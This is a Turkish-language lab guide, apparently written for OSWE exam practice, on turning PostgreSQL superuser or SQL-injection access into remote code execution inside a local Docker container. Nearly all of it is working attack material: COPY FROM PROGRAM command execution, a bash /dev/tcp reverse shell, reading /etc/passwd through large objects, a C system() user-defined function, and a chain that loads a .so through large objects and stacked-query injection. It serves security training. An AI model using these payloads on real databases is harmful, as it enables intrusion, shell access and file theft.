# PostgreSQL RCE — Local Lab (sıfırdan, Docker)

> Teori `README.md`'de. Burası elinin altındaki komut seti: kur → bağlan → üç tekniği sırayla dene → sıfırla. Tamamı localhost, kendi lab'ın.

**Docker vs VM:** Docker. Tek servis için VM ağır/yavaş. Konteyner saniyede kalkar, sürüm sabitlenir (UDF için şart), bozarsan silip yeniden kurarsın.

---

## 1. Docker kurulumu (Kali)
```bash
sudo apt update && sudo apt install -y docker.io
sudo systemctl enable --now docker
sudo usermod -aG docker $USER      # sudo'suz kullanım; çıkış-giriş ya da: newgrp docker
docker run hello-world             # test
```

## 2. PostgreSQL konteyneri
```bash
docker run -d --name pglab -e POSTGRES_PASSWORD=pass -p 5432:5432 postgres:10.18
```
> **ARM (Apple Silicon):** komuta `--platform linux/amd64` ekle. `.so`'yu konteyner içinde derleyeceğiz → mimari her zaman tutar.

Bağlan:
```bash
# psql yoksa: sudo apt install -y postgresql-client
psql "postgresql://postgres:pass@127.0.0.1:5432/postgres"
```

## 3. Teknik 1 — COPY FROM PROGRAM (en kolay RCE)
```sql
SELECT current_setting('is_superuser');     -- 'on'
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;                      -- uid=999(postgres) → komut postgres OS kullanıcısı olarak çalıştı
```

### Reverse shell
Komut **konteyner içinde** çalışır → oradaki `127.0.0.1` Kali değil, konteynerin kendisi. Kali'ye ulaşan adres = Docker bridge gateway, konteynerden **`172.17.0.1`**.

Gateway'i doğrula (konteynerde `ip` yok):
```bash
docker network inspect bridge --format '{{range .IPAM.Config}}{{.Gateway}}{{end}}'
```
Kali'de dinle:
```bash
nc -lvnp 4444
```
Önce bağlantı testi, sonra shell:
```sql
COPY cmd_exec FROM PROGRAM 'bash -c "echo hi > /dev/tcp/172.17.0.1/4444"';   -- nc'ye "hi" düşerse yol açık
COPY cmd_exec FROM PROGRAM 'bash -c "bash -i >& /dev/tcp/172.17.0.1/4444 0>&1"';
```
Shell düşünce psql o COPY'de takılı kalır (normal), nc penceresinde `postgres` olarak interaktif kabuk. Doğrula: `id`, `hostname`, `ls /`.
> Reverse = hedef sana bağlanır. Aldığın shell = **PostgreSQL konteyneri** (`postgres`, uid 999), Kali değil.

## 4. Teknik 2 — Large objects (dosya oku/yaz)
`lo_` = **l**arge **o**bject.
```sql
-- oku
SELECT lo_import('/etc/passwd');            -- OID döner (örn 16385)
SELECT loid, encode(data,'escape') FROM pg_largeobject WHERE loid=16385 LIMIT 1;
-- yaz
SELECT lo_from_bytea(0, decode('68656c6c6f0a','hex'));   -- OID döner
SELECT lo_export(OID_BURAYA, '/tmp/test.txt');           -- konteynerde "hello"
-- temizlik
SELECT lo_unlink(16385);
```

## 5. Teknik 3 — UDF ile RCE

### Yöntem A — mekanizmayı öğren (konteyner içinde derle)
```bash
docker exec -it pglab bash
apt update && apt install -y gcc postgresql-server-dev-10
cat > /tmp/pgsys.c <<'EOF'
#include "postgres.h"
#include "fmgr.h"
#include <stdlib.h>
#ifdef PG_MODULE_MAGIC
PG_MODULE_MAGIC;
#endif
PG_FUNCTION_INFO_V1(sys_exec);
Datum sys_exec(PG_FUNCTION_ARGS){
    char *cmd = text_to_cstring(PG_GETARG_TEXT_PP(0));
    int ret = system(cmd);
    PG_RETURN_INT32(ret);
}
EOF
gcc -I$(pg_config --includedir-server) -shared -fPIC -o /tmp/pgsys.so /tmp/pgsys.c
exit
```
```sql
CREATE FUNCTION sys_exec(text) RETURNS int AS '/tmp/pgsys.so','sys_exec' LANGUAGE C STRICT;
SELECT sys_exec('id > /tmp/udf_out 2>&1');
```
`docker exec pglab cat /tmp/udf_out` ile sonucu gör.

### Yöntem B — gerçekçi (sadece SQL ile .so yükle) ← OSWE'nin istediği zincir
Gerçek sınavda konteynere shell'in yok, sadece SQL var. `.so`'yu large object ile diske yazarsın.
```bash
docker exec pglab xxd -p /tmp/pgsys.so | tr -d '\n' > /tmp/so.hex   # .so'nun hex'i
```
```sql
SELECT lo_from_bytea(0, decode('<so.hex içeriği>','hex'));   -- OID döner
SELECT lo_export(OID_BURAYA, '/tmp/evil.so');
CREATE FUNCTION sys_exec(text) RETURNS int AS '/tmp/evil.so','sys_exec' LANGUAGE C STRICT;
SELECT sys_exec('id > /tmp/b_out 2>&1');
```
Zincir: derle → large object upload → UDF tanımla → çalıştır. Gerçek senaryoda hex'i **stacked query SQLi** ile gönderirsin.

## 6. SQLi bağlamında (opsiyonel, web → RCE)
"DB erişimim var" yerine "web'de SQLi → RCE" zincirini çalışmak için zafiyetli uygulama koy:
```bash
git clone https://github.com/filipkarc/sqli-postgres-rce-privesc-hacking-playground
cd sqli-postgres-rce-privesc-hacking-playground
docker compose up -d        # README'deki porttan eriş
```
Aynı COPY/UDF payload'larını web üzerinden stacked query ile gönderirsin.

## 7. Sıfırla (revert mantığı)
```bash
docker rm -f pglab
docker run -d --name pglab -e POSTGRES_PASSWORD=pass -p 5432:5432 postgres:10.18
```

---

## Checklist
- [ ] COPY FROM PROGRAM — `id` + reverse shell (172.17.0.1)
- [ ] Large objects — lo_import oku / lo_export yaz
- [ ] UDF Yöntem A — konteynerde derle + çalıştır
- [ ] UDF Yöntem B — large object ile .so yükle + çalıştır
- [ ] GitHub playground — web SQLi'den zincir